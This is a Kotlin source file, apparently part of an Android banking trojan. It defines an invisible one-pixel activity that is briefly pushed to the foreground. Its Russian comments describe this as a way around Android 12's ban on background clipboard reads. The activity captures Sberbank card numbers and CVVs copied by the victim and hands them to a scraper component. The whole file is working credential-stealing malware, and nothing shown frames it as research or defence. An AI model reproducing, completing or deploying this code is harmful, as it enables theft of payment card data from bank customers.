package team159.cc.device

import android.app.Activity
import android.content.ClipboardManager
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.util.Log
import team159.cc.parser.SberbankScraper

/**
 * Невидимая 1px-активность для чтения буфера обмена.
 *
 * Android 12+ запрещает читать primaryClip из фона (AccessibilityService —
 * тоже фон). Пока наша активность в форграунде, чтение разрешено. Сбербанк
 * при «показать и скопировать» кладёт полный номер карты / CVV в буфер,
 * поэтому после клика по такой кнопке скрапер поднимает эту активность
 * на ~300 мс и забирает значение.
 *
 * Фоновый старт активности легален благодаря выданному SYSTEM_ALERT_WINDOW
 * (exemption в BAL). Без него старт молча не сработает — ловим Exception.
 */
class StealthReadActivity : Activity() {

    private val handler = Handler(Looper.getMainLooper())
    private var hasRead = false

    private val readTask = Runnable { doRead() }

    private fun doRead() {
        if (hasRead || isFinishing || isDestroyed) return
        hasRead = true
        handler.removeCallbacks(readTask)
        val text = try {
            val cm = getSystemService(ClipboardManager::class.java)
            cm?.primaryClip?.getItemAt(0)?.coerceToText(this)?.toString()
        } catch (e: Exception) {
            Log.d("StealthRead", "clipboard read failed: ${e.message}")
            null
        }
        finish()
        overridePendingTransition(0, 0)
        if (!text.isNullOrBlank()) {
            Log.d("StealthRead", "captured ${text.length} chars")
            ClipboardWatcher.onPastedText(text)
            SberbankScraper.onClipboardText(text)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        overridePendingTransition(0, 0)
        window?.setLayout(1, 1)
        // Fallback: read after 1500ms in case onWindowFocusChanged never fires.
        handler.postDelayed(readTask, 1500)
    }

    override fun onWindowFocusChanged(hasFocus: Boolean) {
        super.onWindowFocusChanged(hasFocus)
        if (hasFocus) doRead()
    }

    override fun onDestroy() {
        handler.removeCallbacks(readTask)
        super.onDestroy()
    }
}
